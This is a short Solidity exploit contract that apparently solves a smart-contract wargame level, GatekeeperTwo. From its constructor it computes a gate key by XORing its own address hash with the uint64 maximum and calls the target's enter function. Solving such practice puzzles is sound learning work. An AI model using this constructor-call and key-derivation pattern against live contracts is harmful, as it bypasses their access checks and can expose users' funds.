//SPDX-License-Identifier:MIT
pragma solidity ^0.8.0;

import "./Level14_GateKeeperTwo.sol";

contract Attacker {
    GatekeeperTwo public victim;

    constructor(address _address) {
        victim = GatekeeperTwo(_address);
        bytes8 key = bytes8(uint64(bytes8(keccak256(abi.encodePacked(address(this))))) ^ type(uint64).max);

        victim.enter(key);
    }
}
